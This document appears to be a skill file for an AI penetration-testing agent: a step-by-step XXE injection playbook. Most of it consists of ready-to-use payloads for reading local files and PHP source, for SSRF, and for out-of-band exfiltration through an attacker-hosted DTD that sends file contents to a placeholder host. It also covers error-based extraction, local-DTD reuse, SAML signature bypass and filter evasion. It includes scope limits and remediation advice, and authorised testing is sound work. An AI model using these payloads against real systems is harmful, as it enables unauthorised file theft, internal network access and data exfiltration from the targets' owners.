---
name: xxe
description: "XML External Entity (XXE) injection testing. Use when a target parses attacker-controlled XML — SOAP/SAML, file uploads (SVG/DOCX/XLSX/EPUB), endpoints taking application/xml, or JSON endpoints that also accept XML — for file read, SSRF, or OOB exfiltration."
metadata:
  user-invocable: "true"
---

# XML External Entity (XXE) Injection

## Start here

Use when the server parses XML of yours: a body in XML, SOAP, SAML, RSS, sitemap, import, and files that hold XML: svg,
docx, xlsx, epub. Also a JSON endpoint that takes XML when you ask.

Test, in this order. The DOCTYPE stands at the very top, after <?xml ...?>, never inside an element.
1. Are entities read at all? One without a file, in a field that comes back:
   <!DOCTYPE a [<!ENTITY t "q7x">]><a>&t;</a>      q7x in the answer = yes
2. A file with one short line: <!DOCTYPE a [<!ENTITY t SYSTEM "file:///etc/hostname">]><a>&t;</a>
   Windows: file:///c:/windows/win.ini     Java: file:///etc/ lists a folder.
3. Nothing comes back? Let it call you, one name per field:
   <!DOCTYPE a [<!ENTITY % p SYSTEM "http://YOURS/f1"> %p;]><a/>      In osm: prove_callback.
4. A call but no data: a DTD on a host of yours reads the file and sends it, or puts it into an error (below).
   No way out, but errors show: use a DTD file that is already on the server (below).
5. Your text is put into XML by the server, or DOCTYPE is refused: XInclude needs none:
   <x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></x>
6. JSON endpoint: the same data as XML, with Content-Type: application/xml (or text/xml):
   {"id":1} becomes <root><id>1</id></root>. First without a DOCTYPE: is it understood?
7. Files: put the DOCTYPE into the svg, into word/document.xml of a docx, xl/workbook.xml or xl/sharedStrings.xml
   of an xlsx, then zip it again. Look where the text is shown, or for the callback.

The file breaks the parse (it holds < or &)? In PHP read it as base64:
   php://filter/convert.base64-encode/resource=/var/www/html/index.php
Then as ssrf: SYSTEM "http://127.0.0.1:8080/" . Only plain GET: no headers, so no IMDSv2, GCP or Azure metadata.

Proof
- The content of /etc/hostname or the first line of /etc/passwd, or a callback from the server with the name of that field.
- On a real program stop there: no keys, no /etc/shadow, no home folders. Never entity bombs (billion laughs): that is DoS.

Do not report
- q7x alone: entities inside the document are normal XML. It needs a file or a call.
- Only a DNS lookup: a filter or a scanner may have done that. Ask for the HTTP request.
- Your browser showing the svg and its entity: the server must do it.
- An error "DOCTYPE is disallowed" or an empty place where &t; stood: it is switched off.

## Reference

### Data out through a DTD of yours

`%file;` inside another entity is allowed only in an external DTD. Written into the request itself, parsers refuse it
("PEReferences forbidden in internal subset"). So the request only loads the DTD:

```xml
<!DOCTYPE a [<!ENTITY % d SYSTEM "http://YOURS/x.dtd"> %d;]><a/>
```

x.dtd, sending it (one short line; a line break mostly stops the request):

```dtd
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; send SYSTEM 'http://YOURS/?d=%file;'>">
%e;
%send;
```

x.dtd, into the error message (more lines are fine):

```dtd
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; err SYSTEM 'file:///nope/%file;'>">
%e;
%err;
```

PHP: `php://filter/convert.base64-encode/resource=/etc/hostname` as the address of `%file;` removes line breaks.

### No way out: a DTD that is on the server

Redefine an entity which that DTD uses. This one is for the fontconfig package (Linux desktops and many images):

```xml
<!DOCTYPE a [
<!ENTITY % l SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
<!ENTITY % expr 'a)>
<!ENTITY &#x25; f SYSTEM "file:///etc/hostname">
<!ENTITY &#x25; e "<!ENTITY &#x26;#x25; r SYSTEM &#x27;file:///nope/&#x25;f;&#x27;>">
&#x25;e;&#x25;r;
<!ELEMENT b (c'>
%l;]><a/>
```

The error says: /nope/HOSTNAME not found. Other systems have other DTD files:
[dtd-finder](https://github.com/GoSecure/dtd-finder) lists them with the entity to use.

### SVG

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY t SYSTEM "file:///etc/hostname">]>
<svg width="300" height="60" xmlns="http://www.w3.org/2000/svg"><text font-size="16" x="0" y="20">&t;</text></svg>
```

Read the text in the picture that the server makes from it. Also try an `<image href="http://YOURS/">` (ssrf).

### EPUB, SAML, SOAP

- EPUB: `META-INF/container.xml` or `content.opf`, for example in `<dc:title>`.
- SAML: the DOCTYPE goes before `<samlp:Response>` or `<samlp:AuthnRequest>`; encode it again as it was (base64, for the redirect
  binding deflate first). It is parsed before the signature is checked, so no valid signature is needed. See saml-injection.
- SOAP forbids a DOCTYPE, yet many parsers take it. If a field holds XML as text, a second parser reads it:

```xml
<soap:Body><foo><![CDATA[<!DOCTYPE a [<!ENTITY % p SYSTEM "http://YOURS/"> %p;]><a/>]]></foo></soap:Body>
```

### A filter looks for DOCTYPE or ENTITY

- The same document in UTF-16 (`iconv -f utf-8 -t utf-16`): the parser sees its byte order mark, a text filter doesn't read it.
- `PUBLIC "x" "file:///etc/hostname"` in place of `SYSTEM`. XInclude. Capitals don't help: XML keywords are case-sensitive.
- Java knows more schemes: `jar:http://YOURS/a.zip!/x`, `netdoc:/etc/hostname` (old versions). PHP: `php://filter`, and `expect://id`
  only with that extension.

### Which parsers

- Off by default: libxml2 from 2.9 (PHP needs LIBXML_NOENT or LIBXML_DTDLOAD), .NET from 4.5.2, Python's own xml modules.
- On by default: Java's DocumentBuilderFactory, SAXParser, XMLInputFactory and TransformerFactory. Start with Java targets.
- Fix to name in the report: refuse DOCTYPE. Java: setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
  Python: defusedxml; .NET: DtdProcessing.Prohibit and XmlResolver = null.

### Tools

- [XXEinjector](https://github.com/enjoiz/XXEinjector), [oxml_xxe](https://github.com/BuffaloWill/oxml_xxe) for docx and xlsx.

### References

- https://portswigger.net/web-security/xxe
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection
